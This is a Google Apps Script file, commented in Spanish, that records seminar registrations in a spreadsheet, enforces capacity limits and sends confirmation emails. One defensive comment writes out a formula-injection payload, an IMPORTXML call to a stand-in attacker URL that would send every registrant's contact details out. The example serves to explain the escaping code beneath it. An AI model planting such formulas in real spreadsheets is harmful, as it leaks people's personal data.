/**
 * Inscripciones a los seminarios de Agustin Destribats
 * ----------------------------------------------------
 * Este codigo NO va en el sitio: va en Google Apps Script, pegado dentro de la planilla
 * que recibe las inscripciones. El paso a paso para instalarlo esta en
 * _docs/formulario-seminarios.md, al lado de este archivo.
 *
 * Que hace, cada vez que alguien manda el formulario de la pagina:
 *   1. descarta el envio si cayo en la trampa de spam,
 *   2. chequea que no falte ningun dato obligatorio,
 *   3. corta la inscripcion si el seminario ya llego al cupo,
 *   4. agrega una fila a la planilla,
 *   5. le avisa por mail a Agustin,
 *   6. le manda un mail de confirmacion a quien se anoto.
 *
 * Ademas arma la planilla entera: columnas, anchos, desplegables para marcar pago y
 * asistencia, colores, filtro y una hoja de Resumen con los totales por seminario. Eso lo
 * hace prepararPlanilla(), que se corre una vez a mano desde el editor, y vuelve a correr
 * sola si algun dia la hoja no esta.
 */

var CONFIG = {
  // A donde llega el aviso de cada inscripcion nueva. Puede ser mas de uno, separados por
  // coma: 'destribats79@gmail.com, otro@gmail.com'.
  MAIL_AVISO: 'destribats79@gmail.com',

  // A donde van las respuestas. Importante cuando el script lo publica alguien que no es
  // Agustin: el mail sale de la cuenta que publico, pero si el inscripto le da Responder,
  // la respuesta llega aca igual.
  MAIL_RESPUESTAS: 'destribats79@gmail.com',

  // Nombres de las dos hojas. Si no existen, se crean solas.
  HOJA: 'Inscripciones',
  HOJA_RESUMEN: 'Resumen',

  // Lugares por DIA, no por opcion del desplegable. En 0 no hay limite.
  // Se cuenta asi porque el que elige "Las dos clases" ocupa un lugar el sabado Y otro el
  // domingo: si se contara por opcion, un cupo de 40 dejaria entrar 80 personas al sabado.
  CUPO: 40,

  // Mail automatico de confirmacion a quien se anota.
  CONFIRMAR_AL_INSCRIPTO: true,

  // Nombre que firma los mails de confirmacion.
  FIRMA: 'Agustin Destribats',

  ZONA: 'America/Argentina/Cordoba',
  IDIOMA: 'es_AR',

  // Tope de mails por hora. NO frena inscripciones: si se pasa, la fila se guarda igual y
  // lo unico que no sale son los mails. Es para que nadie use el formulario para mandar
  // correo desde esta cuenta a direcciones ajenas, ni para quemar la cuota de Gmail.
  MAILS_POR_HORA: 60,

  // Largo maximo de cada campo. Lo que pase, se corta.
  LARGO: 200,
  LARGO_OBSERVACIONES: 1000
};

/**
 * Las clases abiertas.
 *
 * La clave tiene que decir EXACTAMENTE lo mismo que la <option> del formulario en
 * index.html, letra por letra y con los mismos acentos. De aca salen el horario, la
 * direccion y el monto que van en el mail de confirmacion y en la columna Monto.
 *
 * Si no coincide, la inscripcion se guarda igual: lo unico que pasa es que el mail sale
 * sin los datos de la clase y la columna Monto queda vacia.
 */
var SEMINARIOS = {
  'Sábado 19 de diciembre - 18:00 a 20:30': {
    dias: ['sábado'],
    cuando: 'Sábado 19 de diciembre, de 18:00 a 20:30',
    donde: 'Faraday 5167, Ituzaingó',
    monto: 25000
  },
  'Domingo 20 de diciembre - 10:30 a 12:30': {
    dias: ['domingo'],
    cuando: 'Domingo 20 de diciembre, de 10:30 a 12:30',
    donde: 'Faraday 5167, Ituzaingó',
    monto: 25000
  },
  'Las dos clases - sábado y domingo': {
    dias: ['sábado', 'domingo'],
    cuando: 'Sábado 19 de diciembre de 18:00 a 20:30, y domingo 20 de 10:30 a 12:30',
    donde: 'Faraday 5167, Ituzaingó',
    monto: 50000
  }
};

// Como se paga. Va en el mail de confirmacion, no en la pagina.
var PAGO = {
  alias: 'AGUSTIN.DESTRIBATS'
};

/**
 * El orden de esta lista es el orden de las columnas de la planilla.
 *
 * Las que tienen gestion:true no las completa nadie desde la pagina: son las que marca
 * Agustin a mano. Van arriba de todo, pegadas al nombre, porque son las que mas se usan;
 * los datos del formulario quedan despues. El script NUNCA escribe ahi lo que venga del
 * formulario, asi que nadie puede mandar una inscripcion que ya diga "Pago".
 */
var COLUMNAS = [
  { clave: 'fecha_registro', titulo: 'Fecha de registro', ancho: 150, formato: 'dd/MM/yyyy HH:mm' },
  { clave: 'seminario',      titulo: 'Seminario',         ancho: 250 },
  { clave: 'nombre',         titulo: 'Nombre y apellido', ancho: 210 },

  { clave: 'pago', titulo: 'Pago', ancho: 120, gestion: true, defecto: 'Pendiente',
    opciones: ['Pendiente', 'Pagó', 'Exento'],
    colores: { 'Pagó': '#d7ebd5', 'Pendiente': '#fdf2cc', 'Exento': '#e4e6e8' } },

  { clave: 'monto', titulo: 'Monto', ancho: 110, gestion: true, formato: '"$"#,##0' },

  { clave: 'asistencia', titulo: 'Asistencia', ancho: 120, gestion: true, defecto: 'Sin definir',
    opciones: ['Sin definir', 'Presente', 'Ausente'],
    colores: { 'Presente': '#d7ebd5', 'Ausente': '#f8d6d6', 'Sin definir': '#f1f3f4' } },

  { clave: 'edad',           titulo: 'Edad',                ancho: 70 },
  { clave: 'peso',           titulo: 'Peso (kg)',           ancho: 90 },
  { clave: 'email',          titulo: 'Email',               ancho: 230 },
  { clave: 'telefono',       titulo: 'Teléfono',            ancho: 150 },
  { clave: 'club',           titulo: 'Club o escuela',      ancho: 180 },
  { clave: 'experiencia',    titulo: 'Experiencia',         ancho: 170 },
  { clave: 'es_menor',       titulo: '¿Es menor?',          ancho: 100 },
  { clave: 'tutor_nombre',   titulo: 'Adulto responsable',  ancho: 200 },
  { clave: 'tutor_telefono', titulo: 'Teléfono del adulto', ancho: 160 },
  { clave: 'tutor_autoriza', titulo: 'Autoriza',            ancho: 90 },
  { clave: 'observaciones',  titulo: 'Observaciones',       ancho: 300 },

  { clave: 'notas', titulo: 'Notas', ancho: 250, gestion: true }
];

var OBLIGATORIOS = ['seminario', 'nombre', 'edad', 'peso', 'email', 'telefono', 'experiencia'];

/**
 * En una planilla en español el separador de argumentos de las formulas es ";" y no ",".
 * Las formulas de abajo se escriben con coma, que se lee mejor, y se traducen al guardar.
 * Probado: con coma, una planilla en es_AR devuelve "Formula parse error".
 */
var SEPARADOR = (CONFIG.IDIOMA.indexOf('en') === 0) ? ',' : ';';

var ORO = '#efb810';
var NEGRO = '#1a1a1a';


/* ================================== SEGURIDAD ================================== */

/**
 * Google Sheets interpreta como FORMULA cualquier celda cuyo texto empiece con = + - @.
 * Sin esto, alguien puede mandar en el campo nombre algo como
 *   =IMPORTXML("https://sitio-de-el/?d=" & JOIN("|"; A1:R100); "//a")
 * y, apenas Agustin abre la planilla, Google sale a buscar esa direccion y se lleva el
 * nombre, el mail y el telefono de todos los inscriptos. Tambien sirve para meter un
 * =HYPERLINK con una pagina falsa adentro de la planilla.
 *
 * Probado contra el endpoint real: mandando "=1+1" en el nombre, la celda guardaba la
 * formula y mostraba 2. Con la comilla adelante entra como texto y se ve tal cual vino.
 */
function comoTexto(texto) {
  if (texto && '=+-@'.indexOf(texto.charAt(0)) !== -1) return "'" + texto;
  return texto;
}

/** Saca espacios de los bordes y corta lo que pase del largo permitido. */
function recortar(valor, largo) {
  var texto = String(valor === null || valor === undefined ? '' : valor).trim();
  return texto.length > largo ? texto.slice(0, largo) : texto;
}

/** Un control minimo: que haya algo, un arroba, y un dominio con punto. */
function esEmail(texto) {
  var partes = texto.split('@');
  if (partes.length !== 2 || !partes[0]) return false;

  var dominio = partes[1];
  return dominio.indexOf('.') > 0
    && dominio.indexOf(' ') === -1
    && dominio.charAt(dominio.length - 1) !== '.';
}

/**
 * Tope de mails por hora, para que el formulario no se pueda usar como maquina de mandar
 * correo. No bloquea la inscripcion: devuelve false y la fila se guarda igual.
 */
function puedeMandarMails() {
  try {
    var cache = CacheService.getScriptCache();
    var clave = 'mails_' + Math.floor(new Date().getTime() / 3600000);
    var usados = Number(cache.get(clave) || 0);

    if (usados >= CONFIG.MAILS_POR_HORA) return false;

    cache.put(clave, String(usados + 1), 3600);
    return true;
  } catch (err) {
    return true;
  }
}


/* ============================ LO QUE RECIBE EL FORMULARIO ============================ */

function doPost(e) {
  try {
    var datos = (e && e.parameter) ? e.parameter : {};

    // 1. Trampa de spam. El campo "apodo" esta escondido en la pagina: una persona no lo
    //    ve ni lo puede tabular, un robot que completa todo si. Se responde que salio bien
    //    para que no reintente, pero no se guarda nada.
    if (datos.apodo) {
      return responder({ ok: true });
    }

    // 2. Todo lo que viene de afuera se recorta antes de mirarlo. Nada de campos de mil
    //    caracteres inflando la planilla ni el cuerpo de los mails.
    COLUMNAS.forEach(function (col) {
      if (col.gestion) return;
      var largo = (col.clave === 'observaciones') ? CONFIG.LARGO_OBSERVACIONES : CONFIG.LARGO;
      datos[col.clave] = recortar(datos[col.clave], largo);
    });

    // 3. Datos obligatorios.
    for (var i = 0; i < OBLIGATORIOS.length; i++) {
      if (!datos[OBLIGATORIOS[i]]) {
        return responder({ ok: false, mensaje: 'Faltan datos en el formulario. Revisalo y probá de nuevo.' });
      }
    }
    if (datos.es_menor && !datos.tutor_autoriza) {
      return responder({ ok: false, mensaje: 'Para anotar a un menor hace falta la autorización del adulto responsable.' });
    }
    if (!esEmail(datos.email)) {
      return responder({ ok: false, mensaje: 'Revisá el email, parece que tiene algo raro.' });
    }

    // 4. La clase tiene que ser una de las que estan abiertas. Sin esto, cualquiera puede
    //    mandar un POST con el texto que quiera y ese texto termina en la planilla, en el
    //    Resumen y adentro de un mail que sale de esta cuenta.
    var clase = SEMINARIOS[datos.seminario];
    if (!clase) {
      return responder({ ok: false, mensaje: 'Esa clase no está abierta. Elegí una de las opciones de la lista.' });
    }

    var ahora = new Date();
    datos.fecha_registro = Utilities.formatDate(ahora, CONFIG.ZONA, 'dd/MM/yyyy HH:mm');

    // El candado evita que dos inscripciones que llegan en el mismo instante se pisen o
    // que las dos pasen el control de cupo.
    var candado = LockService.getScriptLock();
    candado.waitLock(20000);
    try {
      var hoja = obtenerHoja();

      // 5. Cupo, por cada dia que ocupa la clase elegida. El que se anota a las dos
      //    necesita lugar en los dos dias.
      if (CONFIG.CUPO > 0) {
        for (var d = 0; d < clase.dias.length; d++) {
          if (lugaresOcupados(hoja, clase.dias[d]) >= CONFIG.CUPO) {
            return responder({
              ok: false,
              mensaje: 'Ya no quedan lugares para el ' + clase.dias[d] + '. Escribime por WhatsApp para entrar en la lista de espera.'
            });
          }
        }
      }

      // 4. La fila. En la fecha va una fecha de verdad, no un texto, para que la columna
      //    se pueda ordenar y filtrar por periodo.
      var fila = COLUMNAS.map(function (col) {
        if (col.clave === 'fecha_registro') return ahora;
        if (col.clave === 'monto') return clase.monto || '';
        if (col.gestion) return col.defecto || '';
        return comoTexto(datos[col.clave]);
      });
      hoja.appendRow(fila);

      // appendRow le pone a la celda de fecha el formato que trae por defecto, que muestra
      // los segundos, y pisa el de la columna. Se lo volvemos a poner a la fila nueva.
      var numeroFila = hoja.getLastRow();
      COLUMNAS.forEach(function (col, i) {
        if (col.formato) hoja.getRange(numeroFila, i + 1).setNumberFormat(col.formato);
      });
    } finally {
      candado.releaseLock();
    }

    // 5. y 6. Los mails. Si fallan, la inscripcion ya quedo guardada: no se le avisa a la
    //         persona que algo salio mal, porque para ella salio bien.
    if (puedeMandarMails()) {
      try { avisarAAgustin(datos); } catch (err) {}
      if (CONFIG.CONFIRMAR_AL_INSCRIPTO) {
        try { confirmarAlInscripto(datos); } catch (err) {}
      }
    }

    return responder({ ok: true });

  } catch (err) {
    return responder({ ok: false, mensaje: 'Hubo un error al registrar la inscripción. Probá de nuevo en un rato.' });
  }
}

// Abrir la URL del script en el navegador cae aca: sirve para ver de una que esta publicado.
function doGet() {
  return responder({ ok: true, mensaje: 'El formulario de inscripciones esta activo.' });
}

function responder(objeto) {
  return ContentService
    .createTextOutput(JSON.stringify(objeto))
    .setMimeType(ContentService.MimeType.JSON);
}


/* ================================== LA PLANILLA ================================== */

/**
 * Esta es la que se corre a mano desde el editor, una sola vez, despues de pegar el
 * codigo. Deja la planilla lista y presentable antes de que llegue la primera
 * inscripcion. Se puede volver a correr cuando sea: no borra ninguna fila.
 */
function prepararPlanilla() {
  var planilla = SpreadsheetApp.getActiveSpreadsheet();

  // Sin el idioma argentino, los montos salen con coma de miles ($25,000) y las fechas
  // con el formato de Estados Unidos.
  try { planilla.setSpreadsheetTimeZone(CONFIG.ZONA); } catch (err) {}
  try { planilla.setSpreadsheetLocale(CONFIG.IDIOMA); } catch (err) {}

  var hoja = planilla.getSheetByName(CONFIG.HOJA);
  if (!hoja) hoja = planilla.insertSheet(CONFIG.HOJA);

  // Los titulos primero y afuera del try: si lo demas falla, la planilla igual sirve.
  if (hoja.getLastRow() === 0) {
    hoja.appendRow(COLUMNAS.map(function (col) { return col.titulo; }));
  }

  try { darFormato(hoja); } catch (err) {}
  try { armarResumen(planilla); } catch (err) {}
  try { borrarHojaVacia(planilla); } catch (err) {}

  return hoja;
}

/**
 * La que usa doPost. Si la hoja ya existe y tiene algo, no toca nada: formatear en cada
 * inscripcion seria lento y no hace falta.
 */
function obtenerHoja() {
  var hoja = SpreadsheetApp.getActiveSpreadsheet().getSheetByName(CONFIG.HOJA);
  if (hoja && hoja.getLastRow() > 0) return hoja;
  return prepararPlanilla();
}

function darFormato(hoja) {
  var filas = hoja.getMaxRows();
  var total = COLUMNAS.length;

  if (hoja.getMaxColumns() > total) {
    hoja.deleteColumns(total + 1, hoja.getMaxColumns() - total);
  }

  var encabezado = hoja.getRange(1, 1, 1, total);
  encabezado
    .setBackground(NEGRO)
    .setFontColor(ORO)
    .setFontWeight('bold')
    .setFontSize(11)
    .setVerticalAlignment('middle')
    .setHorizontalAlignment('left');
  hoja.setRowHeight(1, 38);

  // Con el titulo y las tres primeras columnas quietas se puede mirar cualquier columna
  // sin perder de vista de quien es la fila.
  hoja.setFrozenRows(1);
  hoja.setFrozenColumns(3);

  // Las filas no crecen de alto por un texto largo: el que lo quiera leer entero toca la celda.
  hoja.getRange(1, 1, filas, total).setWrapStrategy(SpreadsheetApp.WrapStrategy.CLIP);

  COLUMNAS.forEach(function (col, i) {
    var numero = i + 1;
    hoja.setColumnWidth(numero, col.ancho);

    var cuerpo = hoja.getRange(2, numero, filas - 1, 1);
    if (col.formato) cuerpo.setNumberFormat(col.formato);

    if (col.opciones) {
      cuerpo.setDataValidation(
        SpreadsheetApp.newDataValidation()
          .requireValueInList(col.opciones, true)
          .setAllowInvalid(false)
          .build()
      );
      cuerpo.setHorizontalAlignment('center');
    }
  });

  aplicarColores(hoja, filas);
  aplicarBandas(hoja, filas, total);
  aplicarFiltro(hoja, filas, total);
}

/** Pago y asistencia se pintan solos segun lo que diga la celda. */
function aplicarColores(hoja, filas) {
  var reglas = [];

  COLUMNAS.forEach(function (col, i) {
    if (!col.colores) return;
    var rango = hoja.getRange(2, i + 1, filas - 1, 1);

    Object.keys(col.colores).forEach(function (valor) {
      reglas.push(
        SpreadsheetApp.newConditionalFormatRule()
          .whenTextEqualTo(valor)
          .setBackground(col.colores[valor])
          .setRanges([rango])
          .build()
      );
    });
  });

  hoja.setConditionalFormatRules(reglas);
}

function aplicarBandas(hoja, filas, total) {
  hoja.getBandings().forEach(function (banda) { banda.remove(); });
  hoja.getRange(2, 1, filas - 1, total)
    .applyRowBanding(SpreadsheetApp.BandingTheme.LIGHT_GREY, false, false);
}

function aplicarFiltro(hoja, filas, total) {
  var filtro = hoja.getFilter();
  if (filtro) filtro.remove();
  hoja.getRange(1, 1, filas, total).createFilter();
}

/** Google deja una "Hoja 1" vacia al crear la planilla. Si quedo sin usar, se va. */
function borrarHojaVacia(planilla) {
  planilla.getSheets().forEach(function (hoja) {
    var nombre = hoja.getName();
    if (nombre === CONFIG.HOJA || nombre === CONFIG.HOJA_RESUMEN) return;
    if (planilla.getSheets().length <= 1) return;
    if (hoja.getLastRow() === 0 && hoja.getLastColumn() === 0) planilla.deleteSheet(hoja);
  });
}


/* =================================== EL RESUMEN =================================== */

/**
 * Una fila por seminario con los totales, todo con formulas: se actualiza solo a medida
 * que entran inscripciones y a medida que Agustin marca pagos y asistencias.
 */
function armarResumen(planilla) {
  var hoja = planilla.getSheetByName(CONFIG.HOJA_RESUMEN);
  if (!hoja) hoja = planilla.insertSheet(CONFIG.HOJA_RESUMEN, 0);

  hoja.clear();

  var sem = referencia('seminario');
  var pago = referencia('pago');
  var monto = referencia('monto');
  var asis = referencia('asistencia');

  var titulos = ['Seminario', 'Inscriptos', 'Pagaron', 'Falta cobrar', 'Recaudado', 'Presentes', 'Ausentes'];
  hoja.getRange(1, 1, 1, titulos.length)
    .setValues([titulos])
    .setBackground(NEGRO)
    .setFontColor(ORO)
    .setFontWeight('bold')
    .setFontSize(11)
    .setVerticalAlignment('middle');
  hoja.setRowHeight(1, 38);
  hoja.setFrozenRows(1);

  // La primera columna lista los seminarios que aparecen en las inscripciones; las demas
  // cuentan sobre esa lista, asi que la tabla crece sola.
  var formulas = [
    '=IFERROR(SORT(UNIQUE(FILTER(' + sem + ', ' + sem + '<>""))), "")',
    contar('COUNTIF(' + sem + ', A2:A)'),
    contar('COUNTIFS(' + sem + ', A2:A, ' + pago + ', "Pagó")'),
    contar('COUNTIFS(' + sem + ', A2:A, ' + pago + ', "Pendiente")'),
    // SUMIFS no se expande fila por fila adentro de ARRAYFORMULA: devolvia siempre 0,
    // probado en la planilla. Pegando seminario y pago en una sola clave, SUMIF si se
    // expande y da bien.
    contar('SUMIF(' + sem + ' & "|" & ' + pago + ', A2:A & "|Pagó", ' + monto + ')'),
    contar('COUNTIFS(' + sem + ', A2:A, ' + asis + ', "Presente")'),
    contar('COUNTIFS(' + sem + ', A2:A, ' + asis + ', "Ausente")')
  ];

  formulas.forEach(function (formula, i) {
    hoja.getRange(2, i + 1).setFormula(conSeparador(formula));
  });

  hoja.setColumnWidth(1, 280);
  for (var c = 2; c <= titulos.length; c++) hoja.setColumnWidth(c, 115);
  hoja.getRange(2, 2, hoja.getMaxRows() - 1, titulos.length - 1).setHorizontalAlignment('center');
  hoja.getRange(2, 5, hoja.getMaxRows() - 1, 1).setNumberFormat('"$"#,##0');
}

/** Devuelve 'Inscripciones'!B2:B para la columna que se le pida. */
function referencia(clave) {
  var letra = letraColumna(indiceDe(clave));
  return "'" + CONFIG.HOJA + "'!" + letra + '2:' + letra;
}

/** Cambia las comas que separan argumentos por el separador del idioma de la planilla. */
function conSeparador(formula) {
  if (SEPARADOR === ',') return formula;

  var afuera = true;
  var salida = '';
  for (var i = 0; i < formula.length; i++) {
    var c = formula.charAt(i);
    if (c === '"') afuera = !afuera;
    salida += (c === ',' && afuera) ? SEPARADOR : c;
  }
  return salida;
}

/** Envuelve una cuenta para que se calcule en toda la columna y no muestre ceros de mas. */
function contar(expresion) {
  return '=ARRAYFORMULA(IF(A2:A="", "", ' + expresion + '))';
}

/** 25000 -> $25.000 */
function plata(numero) {
  var texto = String(Math.round(numero));
  var partes = [];
  while (texto.length > 3) {
    partes.unshift(texto.slice(-3));
    texto = texto.slice(0, -3);
  }
  partes.unshift(texto);
  return '$' + partes.join('.');
}

function letraColumna(indice) {
  var n = indice + 1;
  var letra = '';
  while (n > 0) {
    var resto = (n - 1) % 26;
    letra = String.fromCharCode(65 + resto) + letra;
    n = Math.floor((n - 1) / 26);
  }
  return letra;
}

function indiceDe(clave) {
  for (var i = 0; i < COLUMNAS.length; i++) {
    if (COLUMNAS[i].clave === clave) return i;
  }
  return -1;
}

/**
 * Cuantas personas ocupan lugar un dia. Suma las que eligieron ese dia solo y las que se
 * anotaron a las dos clases, que ocupan lugar los dos dias.
 */
function lugaresOcupados(hoja, dia) {
  if (hoja.getLastRow() < 2) return 0;

  var columna = indiceDe('seminario') + 1;
  var valores = hoja.getRange(2, columna, hoja.getLastRow() - 1, 1).getValues();
  var total = 0;

  for (var i = 0; i < valores.length; i++) {
    var clase = SEMINARIOS[String(valores[i][0]).trim()];
    if (clase && clase.dias.indexOf(dia) !== -1) total++;
  }
  return total;
}


/* ===================================== MAILS ===================================== */

function avisarAAgustin(datos) {
  var lineas = COLUMNAS
    .filter(function (col) { return !col.gestion && col.clave !== 'fecha_registro' && datos[col.clave]; })
    .map(function (col) { return col.titulo + ': ' + datos[col.clave]; });

  lineas.push('');
  lineas.push('Inscripcion registrada el ' + datos.fecha_registro + '.');
  lineas.push('La planilla completa: ' + SpreadsheetApp.getActiveSpreadsheet().getUrl());

  MailApp.sendEmail({
    to: CONFIG.MAIL_AVISO,
    subject: 'Nueva inscripcion al seminario: ' + datos.nombre,
    body: lineas.join('\n'),
    replyTo: datos.email
  });
}

function confirmarAlInscripto(datos) {
  // doPost ya rechazo las clases que no estan en la lista, asi que siempre hay datos.
  var clase = SEMINARIOS[datos.seminario] || {};

  // Las lineas en null se caen: si la clase no esta en SEMINARIOS, el mail sale igual
  // pero sin horario, direccion ni monto.
  var cuerpo = [
    'Hola ' + datos.nombre + ',',
    '',
    'Recibi tu inscripcion a: ' + datos.seminario + '.',
    '',
    clase.cuando ? 'Cuando: ' + clase.cuando : null,
    clase.donde ? 'Donde: ' + clase.donde : null,
    clase.monto ? 'Valor: ' + plata(clase.monto) : null,
    '',
    (clase.monto && PAGO.alias)
      ? 'Para reservar tu lugar, transferi al alias ' + PAGO.alias + ' y mandame el comprobante respondiendo este mail.'
      : 'Te escribo en los proximos dias para confirmarte lugar y horario.',
    '',
    'Cualquier duda, respondeme.',
    '',
    'Nos vemos,',
    CONFIG.FIRMA
  ]
    .filter(function (linea) { return linea !== null; })
    // sin esto, cuando no hay datos de la clase quedan dos renglones vacios seguidos
    .filter(function (linea, i, todas) { return !(linea === '' && todas[i - 1] === ''); })
    .join('\n');

  MailApp.sendEmail({
    to: datos.email,
    subject: 'Recibi tu inscripcion al seminario',
    body: cuerpo,
    name: CONFIG.FIRMA,
    replyTo: CONFIG.MAIL_RESPUESTAS
  });
}
